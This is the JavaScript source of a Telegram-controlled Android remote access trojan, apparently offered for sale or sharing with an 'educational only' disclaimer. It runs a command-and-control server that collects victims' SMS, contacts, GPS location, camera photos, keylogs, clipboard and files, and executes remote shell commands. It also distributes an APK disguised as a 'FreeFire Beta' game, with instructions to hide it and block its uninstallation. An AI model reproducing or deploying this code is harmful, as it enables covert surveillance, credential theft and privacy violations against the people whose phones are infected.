// ============================================
// TIO OFFICIAL PREMIUM - TELEGRAM BOT RAT
// Dev: Tio Official
// Version: 2.0.0 - Panel Deployment
// Fitur: ASLI CONTROL - NO SIMULASI
// ============================================

const TelegramBot = require('node-telegram-bot-api');
const config = require('./config');
const fs = require('fs-extra');
const moment = require('moment');
const { v4: uuidv4 } = require('uuid');
const express = require('express');
const bodyParser = require('body-parser');
const cors = require('cors');
const path = require('path');
const WebSocket = require('ws');

// Initialize Express
const app = express();
app.use(cors());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

// Initialize bot
const bot = new TelegramBot(config.BOT_TOKEN, { polling: true });

// ============================================
// DATABASE MANAGER
// ============================================
let targets = [];
let keylogs = {};
let selectedTarget = null;
let clients = {}; // WebSocket clients

// Load database
if (fs.existsSync(config.DATA_FILE)) {
    try {
        const data = fs.readJSONSync(config.DATA_FILE);
        targets = data.targets || [];
        keylogs = data.keylogs || {};
        selectedTarget = data.selectedTarget || null;
        console.log('✅ Database loaded');
    } catch (e) {
        console.log('⚠️ Failed to load database, using new');
    }
}

// Save database
function saveDB() {
    const data = {
        targets,
        keylogs,
        selectedTarget,
        lastUpdate: moment().toISOString()
    };
    fs.writeJSONSync(config.DATA_FILE, data, { spaces: 2 });
}

// ============================================
// WEBSOCKET SERVER UNTUK CLIENT
// ============================================
const wss = new WebSocket.Server({ port: config.PORT + 1 });

wss.on('connection', (ws) => {
    console.log('🔌 New client connected');
    
    ws.on('message', async (message) => {
        try {
            const data = JSON.parse(message.toString());
            
            // Register client
            if (data.type === 'register') {
                const clientId = data.clientId || uuidv4();
                clients[clientId] = ws;
                ws.clientId = clientId;
                
                // Add to targets
                const targetData = {
                    id: clientId,
                    model: data.model || 'Unknown',
                    android: data.android || 'Unknown',
                    ip: data.ip || 'Unknown',
                    country: data.country || 'Unknown',
                    operator: data.operator || 'Unknown',
                    battery: data.battery || 0,
                    firstSeen: moment().toISOString(),
                    lastSeen: moment().toISOString(),
                    active: true
                };
                
                // Update or add
                const existing = targets.find(t => t.id === clientId);
                if (existing) {
                    Object.assign(existing, targetData);
                    existing.lastSeen = moment().toISOString();
                } else {
                    targets.push(targetData);
                }
                
                saveDB();
                
                // Notify admin
                for (const adminId of config.ADMINS) {
                    bot.sendMessage(
                        adminId,
                        `✅ **New Target Connected!**\n\n` +
                        `🆔 ID: \`${clientId}\`\n` +
                        `📱 Model: ${data.model || 'Unknown'}\n` +
                        `🤖 Android: ${data.android || 'Unknown'}\n` +
                        `📍 Country: ${data.country || 'Unknown'}\n` +
                        `🕒 Time: ${moment().format('HH:mm:ss')}`,
                        { parse_mode: 'Markdown' }
                    );
                }
            }
            
            // Handle SMS data
            else if (data.type === 'sms') {
                const targetId = data.targetId || ws.clientId;
                const smsList = data.sms || [];
                
                if (targetId && smsList.length > 0) {
                    const target = targets.find(t => t.id === targetId);
                    const adminId = config.ADMIN_ID;
                    
                    let smsText = `📱 **SMS dari ${target?.model || 'Target'}**\n\n`;
                    smsList.slice(0, 10).forEach((sms, i) => {
                        smsText += `${i+1}. 📞 *${sms.number}*\n`;
                        smsText += `   📝 ${sms.body}\n`;
                        smsText += `   🕒 ${sms.date}\n\n`;
                    });
                    
                    bot.sendMessage(adminId, smsText, { parse_mode: 'Markdown' });
                }
            }
            
            // Handle location
            else if (data.type === 'location') {
                const targetId = data.targetId || ws.clientId;
                const lat = data.lat;
                const lng = data.lng;
                
                if (targetId && lat && lng) {
                    const target = targets.find(t => t.id === targetId);
                    const adminId = config.ADMIN_ID;
                    
                    // Send location
                    bot.sendLocation(adminId, lat, lng);
                    
                    // Send text
                    bot.sendMessage(
                        adminId,
                        `📍 **Lokasi ${target?.model || 'Target'}**\n\n` +
                        `Lat: ${lat}\n` +
                        `Lng: ${lng}\n` +
                        `🗺️ Google Maps: https://maps.google.com/?q=${lat},${lng}`,
                        { parse_mode: 'Markdown' }
                    );
                }
            }
            
            // Handle photo
            else if (data.type === 'photo') {
                const targetId = data.targetId || ws.clientId;
                const photoBase64 = data.photo;
                
                if (targetId && photoBase64) {
                    const target = targets.find(t => t.id === targetId);
                    const adminId = config.ADMIN_ID;
                    
                    const photoBuffer = Buffer.from(photoBase64, 'base64');
                    bot.sendPhoto(adminId, photoBuffer, {
                        caption: `📸 Foto dari ${target?.model || 'Target'} - ${moment().format('HH:mm:ss')}`
                    });
                }
            }
            
            // Handle file
            else if (data.type === 'file') {
                const targetId = data.targetId || ws.clientId;
                const fileBase64 = data.file;
                const fileName = data.fileName || 'file.bin';
                
                if (targetId && fileBase64) {
                    const target = targets.find(t => t.id === targetId);
                    const adminId = config.ADMIN_ID;
                    
                    const fileBuffer = Buffer.from(fileBase64, 'base64');
                    bot.sendDocument(adminId, fileBuffer, {
                        filename: fileName,
                        caption: `📁 File dari ${target?.model || 'Target'}`
                    });
                }
            }
            
            // Handle keylog
            else if (data.type === 'keylog') {
                const targetId = data.targetId || ws.clientId;
                const log = data.log;
                
                if (targetId && log) {
                    if (!keylogs[targetId]) keylogs[targetId] = [];
                    keylogs[targetId].push({
                        time: moment().toISOString(),
                        data: log
                    });
                    
                    // Keep only last 100
                    if (keylogs[targetId].length > 100) {
                        keylogs[targetId] = keylogs[targetId].slice(-100);
                    }
                    
                    saveDB();
                }
            }
            
            // Handle command response
            else if (data.type === 'command_response') {
                const targetId = data.targetId || ws.clientId;
                const response = data.response;
                const command = data.command;
                
                if (targetId && response) {
                    const target = targets.find(t => t.id === targetId);
                    const adminId = config.ADMIN_ID;
                    
                    bot.sendMessage(
                        adminId,
                        `📤 **Response dari ${target?.model || 'Target'}**\n` +
                        `Command: \`${command}\`\n\n` +
                        `\`\`\`\n${response.substring(0, 3000)}\n\`\`\``,
                        { parse_mode: 'Markdown' }
                    );
                }
            }
            
        } catch (err) {
            console.error('WebSocket error:', err.message);
        }
    });
    
    ws.on('close', () => {
        console.log('🔌 Client disconnected');
        if (ws.clientId) {
            const target = targets.find(t => t.id === ws.clientId);
            if (target) {
                target.active = false;
                target.lastSeen = moment().toISOString();
                saveDB();
            }
            delete clients[ws.clientId];
        }
    });
});

// ============================================
// SEND COMMAND TO TARGET
// ============================================
async function sendToTarget(targetId, command, params = {}) {
    const ws = clients[targetId];
    if (!ws || ws.readyState !== WebSocket.OPEN) {
        return { success: false, error: 'Target offline' };
    }
    
    return new Promise((resolve) => {
        const messageId = uuidv4();
        
        const handler = (response) => {
            if (response.messageId === messageId) {
                wss.removeListener('message', handler);
                resolve({ success: true, data: response.data });
            }
        };
        
        wss.on('message', handler);
        
        ws.send(JSON.stringify({
            type: 'command',
            command,
            params,
            messageId
        }));
        
        // Timeout after 30 seconds
        setTimeout(() => {
            wss.removeListener('message', handler);
            resolve({ success: false, error: 'Timeout' });
        }, 30000);
    });
}

// ============================================
// BANNER & MENU
// ============================================
const BANNER = `
╔══════════════════════════════════════════════════════╗
║     🔥 TIO OFFICIAL PREMIUM - TELEGRAM RAT 🔥       ║
║  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━  ║
║  👑 Dev: %s
║  ⚡ Version: %s | Mode: PANEL
╚══════════════════════════════════════════════════════╝
`;

const MAIN_MENU = `
👤 **Admin:** %s
📊 **Status:** ONLINE | PANEL MODE
📱 **Targets:** %d connected
🎯 **Selected:** %s

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

📱 **INFO** → /info /bat /net
💬 **SMS** → /sms /send /contacts
📁 **FILES** → /files /get /collect
📸 **CAMERA** → /cam0 /cam1 /mic
📍 **LOCATION** → /loc /gmap
🎯 **FEATURES** → /keylog /notif /clip
📋 **MANAGE** → /targets /select /broadcast
⚡ **POWER** → /ssh /alert /lock
❓ **HELP** → /fitur

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
⚠️ **EDUCATIONAL PURPOSE ONLY**
`;

// ============================================
// COMMAND HANDLERS
// ============================================

// /start
bot.onText(/\/start/, async (msg) => {
    const chatId = msg.chat.id;
    const firstName = msg.from.first_name || 'User';
    
    if (!config.isAdmin(chatId)) {
        return bot.sendMessage(chatId, `⛔ **AKSES DITOLAK!**\n\nMaaf ${firstName}, kamu bukan admin.`);
    }
    
    const selectedName = selectedTarget 
        ? targets.find(t => t.id === selectedTarget)?.model || selectedTarget 
        : 'None';
    
    const menu = MAIN_MENU
        .replace('%s', firstName)
        .replace('%d', targets.filter(t => t.active).length.toString())
        .replace('%s', selectedName);
    
    bot.sendMessage(
        chatId,
        `\`\`\`\n${BANNER.replace('%s', config.DEV).replace('%s', config.VERSION)}\n\`\`\`` +
        menu,
        { parse_mode: 'Markdown' }
    );
});

// /fitur
bot.onText(/\/fitur/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    const fitur = `
📋 **DAFTAR FITUR BOT TIO OFFICIAL**

📱 **INFO DEVICE**
/info - Info lengkap device target 
/bat - Status baterai target 
/net - Info jaringan 

💬 **SMS & KONTAK**
/sms - Lihat semua SMS inbox target 
/send [nomor] [pesan] - Kirim SMS
/sendall [pesan] - Kirim SMS ke semua kontak
/contacts - Ambil semua kontak
/call [nomor] - Lakukan panggilan
/call_logs - Riwayat panggilan

📁 **FILE MANAGER**
/files [path] - List file
/get [path] - Download file
/collect [path] - Download folder (zip)
/put [url] [path] - Upload file ke target
/del [path] - Hapus file
/dcim - Akses folder DCIM
/downloads - Akses folder Download

📸 **MEDIA**
/cam0 - Foto kamera belakang
/cam1 - Foto kamera depan
/mic [detik] - Rekam mikrofon
/screen - Screenshot layar
/webcam [delay] - Ambil foto dari webcam

📍 **LOKASI**
/loc - Lokasi GPS real-time
/gmap - Link Google Maps

📊 **APLIKASI**
/apps - List aplikasi terinstall
/uninstall [package] - Uninstall aplikasi
/startup - List startup apps

🎯 **FITUR KHUSUS**
/getapks - 🔥 ambil apps gummy 
/keylog start - Aktifkan keylogger
/keylog stop - Matikan keylogger
/keylog get - Ambil hasil keylogger
/notif - Baca notifikasi terbaru
/notif send [judul] [isi] [link] - Kirim notifikasi palsu
/clip - Ambil clipboard
/toast [pesan] - Tampilkan popup
/vibrate [ms] - Getar device
/alert [pesan] - Tampilkan alert popup
/lock - Kunci layar target
/reroll - Ganti ID target
/selfdestruct - Self uninstall

📋 **MANAGEMENT**
/targets - List semua target
/select [id] - Pilih target
/broadcast [pesan] - Kirim ke semua target
/restart - Restart bot
/stats - Statistik bot
/fitur - Menu ini

⚡ **POWER COMMANDS**
/ssh [command] - Eksekusi shell command
/wipe - Hapus semua data (❗)

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
`;
    
    bot.sendMessage(chatId, fitur, { parse_mode: 'Markdown' });
});

// /targets
bot.onText(/\/targets/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    const active = targets.filter(t => t.active);
    const inactive = targets.filter(t => !t.active);
    
    if (active.length === 0 && inactive.length === 0) {
        return bot.sendMessage(chatId, '📭 **Belum ada target terhubung.**');
    }
    
    let result = '📋 **DAFTAR TARGET**\n\n';
    
    if (active.length > 0) {
        result += '🟢 **ONLINE:**\n';
        active.forEach((t, i) => {
            result += `${i+1}. 🆔 \`${t.id}\`\n`;
            result += `   📱 ${t.model} | ${t.android}\n`;
            result += `   🔋 ${t.battery}% | 🕒 ${moment(t.lastSeen).fromNow()}\n`;
        });
    }
    
    if (inactive.length > 0) {
        result += '\n⚫ **OFFLINE:**\n';
        inactive.forEach((t, i) => {
            result += `${i+1}. 🆔 \`${t.id}\` - ${t.model}\n`;
        });
    }
    
    bot.sendMessage(chatId, result, { parse_mode: 'Markdown' });
});

// /select
bot.onText(/\/select (.+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    const targetId = match[1].trim();
    const target = targets.find(t => t.id === targetId);
    
    if (!target) {
        return bot.sendMessage(chatId, `❌ Target \`${targetId}\` tidak ditemukan.`);
    }
    
    selectedTarget = targetId;
    saveDB();
    
    bot.sendMessage(
        chatId,
        `✅ **Target selected!**\n\n` +
        `📱 Model: ${target.model}\n` +
        `🆔 ID: \`${targetId}\`\n` +
        `📍 Country: ${target.country}\n` +
        `🕒 Last seen: ${moment(target.lastSeen).fromNow()}\n\n` +
        `Sekarang kamu bisa menggunakan command untuk mengontrol target ini.`
    );
});

// /info
bot.onText(/\/info/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!** Gunakan /select [id]');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    const result = await sendToTarget(selectedTarget, 'info');
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal mengirim command ke target.');
    }
    
    bot.sendMessage(chatId, result.data, { parse_mode: 'Markdown' });
});

// /sms
bot.onText(/\/sms/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!**');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    bot.sendMessage(chatId, '📱 **Mengambil SMS target...**');
    
    const result = await sendToTarget(selectedTarget, 'get_sms');
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal mengambil SMS.');
    }
});

// /loc
bot.onText(/\/loc/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!**');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    bot.sendMessage(chatId, '📍 **Mendapatkan lokasi target...**');
    
    const result = await sendToTarget(selectedTarget, 'get_location');
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal mengambil lokasi.');
    }
});

// /cam0
bot.onText(/\/cam0/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!**');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    bot.sendMessage(chatId, '📸 **Mengambil foto kamera belakang...**');
    
    const result = await sendToTarget(selectedTarget, 'take_photo', { camera: 0 });
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal mengambil foto.');
    }
});

// /cam1
bot.onText(/\/cam1/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!**');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    bot.sendMessage(chatId, '📸 **Mengambil foto kamera depan...**');
    
    const result = await sendToTarget(selectedTarget, 'take_photo', { camera: 1 });
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal mengambil foto.');
    }
});

// /contacts
bot.onText(/\/contacts/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!**');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    bot.sendMessage(chatId, '👤 **Mengambil kontak target...**');
    
    const result = await sendToTarget(selectedTarget, 'get_contacts');
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal mengambil kontak.');
    }
});

// /clip
bot.onText(/\/clip/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!**');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    const result = await sendToTarget(selectedTarget, 'get_clipboard');
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal mengambil clipboard.');
    }
});

// /getapks
bot.onText(/\/getapks/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    bot.sendMessage(chatId, '📤 **Menyiapkan APK target...**');
    
    const apkPath = path.join(__dirname, 'builder', 'freefirebeta.apk');
    
    if (fs.existsSync(apkPath)) {
        bot.sendDocument(
            chatId,
            apkPath,
            {
                caption: 
`🔥 **FreeFire Beta v2.100.3**

📱 **Cara Install:**
1. Install APK di HP target
2. Buka aplikasi setelah install
3. Grant SEMUA izin yang diminta
4. Aplikasi akan hilang dari menu (hidden mode)
5. Tidak bisa di-uninstall (Device Admin)
6. Auto start setiap HP restart

👑 **Dev:** ${config.DEV}
⚡ **Version:** ${config.VERSION}

⚠️ **Untuk edukasi saja!**`
            }
        );
    } else {
        bot.sendMessage(
            chatId,
            '❌ **File APK belum tersedia.**\n\n' +
            'Silakan taruh file APK di folder `builder/freefirebeta.apk`'
        );
    }
});

// /ssh
bot.onText(/\/ssh (.+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (!selectedTarget) {
        return bot.sendMessage(chatId, '❌ **Pilih target dulu!**');
    }
    
    const target = targets.find(t => t.id === selectedTarget);
    if (!target || !target.active) {
        return bot.sendMessage(chatId, '❌ **Target offline!**');
    }
    
    const command = match[1].trim();
    bot.sendMessage(chatId, `⚡ **Executing:** \`${command}\``);
    
    const result = await sendToTarget(selectedTarget, 'exec_command', { command });
    if (!result.success) {
        return bot.sendMessage(chatId, '❌ Gagal execute command.');
    }
});

// /broadcast
bot.onText(/\/broadcast (.+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    const message = match[1].trim();
    const activeTargets = targets.filter(t => t.active);
    
    let sent = 0;
    for (const target of activeTargets) {
        const result = await sendToTarget(target.id, 'show_toast', { message });
        if (result.success) sent++;
    }
    
    bot.sendMessage(chatId, `📢 **Broadcast terkirim ke ${sent}/${activeTargets.length} target**`);
});

// /stats
bot.onText(/\/stats/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    const activeCount = targets.filter(t => t.active).length;
    const keylogCount = Object.keys(keylogs).length;
    
    const stats = 
`📊 **STATISTIK BOT**

📱 **Targets**
• Total: ${targets.length}
• Online: ${activeCount}
• Offline: ${targets.length - activeCount}

🔐 **Keylogger**
• Active targets: ${keylogCount}
• Total logs: ${Object.values(keylogs).flat().length}

⚙️ **System**
• Uptime: ${process.uptime().toFixed(0)}s
• Memory: ${(process.memoryUsage().rss / 1024 / 1024).toFixed(2)} MB
• Version: ${config.VERSION}

🌐 **Server**
• Port: ${config.PORT}
• WS Port: ${config.PORT + 1}
`;
    
    bot.sendMessage(chatId, stats, { parse_mode: 'Markdown' });
});

// /restart
bot.onText(/\/restart/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    bot.sendMessage(chatId, '🔄 **Merestart bot...**');
    saveDB();
    process.exit(0);
});

// /help
bot.onText(/\/help/, async (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    bot.sendMessage(chatId, 'Ketik /start untuk menu utama atau /fitur untuk daftar fitur lengkap.');
});

// Unknown commands
bot.on('message', (msg) => {
    const chatId = msg.chat.id;
    if (!config.isAdmin(chatId)) return;
    
    if (msg.text && msg.text.startsWith('/')) {
        bot.sendMessage(chatId, '❌ Perintah tidak dikenal. Ketik /start untuk menu.');
    }
});

// ============================================
// EXPRESS SERVER
// ============================================
app.get('/', (req, res) => {
    res.send(`
        <h1>🔥 TIO OFFICIAL PREMIUM</h1>
        <p>Bot is running!</p>
        <p>Version: ${config.VERSION}</p>
        <p>Targets: ${targets.filter(t => t.active).length} online</p>
    `);
});

app.get('/api/stats', (req, res) => {
    res.json({
        status: 'online',
        version: config.VERSION,
        targets: {
            total: targets.length,
            online: targets.filter(t => t.active).length
        },
        uptime: process.uptime()
    });
});

app.listen(config.PORT, () => {
    console.log(`🌐 Web server running on port ${config.PORT}`);
});

// ============================================
// STARTUP
// ============================================
console.log(`
╔══════════════════════════════════════════════════════════════╗
║           🔥 TIO OFFICIAL PREMIUM - BOT ACTIVE 🔥            ║
║  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━  ║
║  👑 Dev: ${config.DEV.padEnd(35)}║
║  ⚡ Version: ${config.VERSION.padEnd(34)}║
║  🌐 Port: ${config.PORT} | WS Port: ${config.PORT + 1}${' '.repeat(20)}║
║  📅 Started: ${moment().format('DD/MM/YYYY HH:mm:ss').padEnd(28)}║
╚══════════════════════════════════════════════════════════════╝
`);

// Graceful shutdown
process.on('SIGINT', () => {
    console.log('\n🛑 Shutting down...');
    saveDB();
    process.exit(0);
});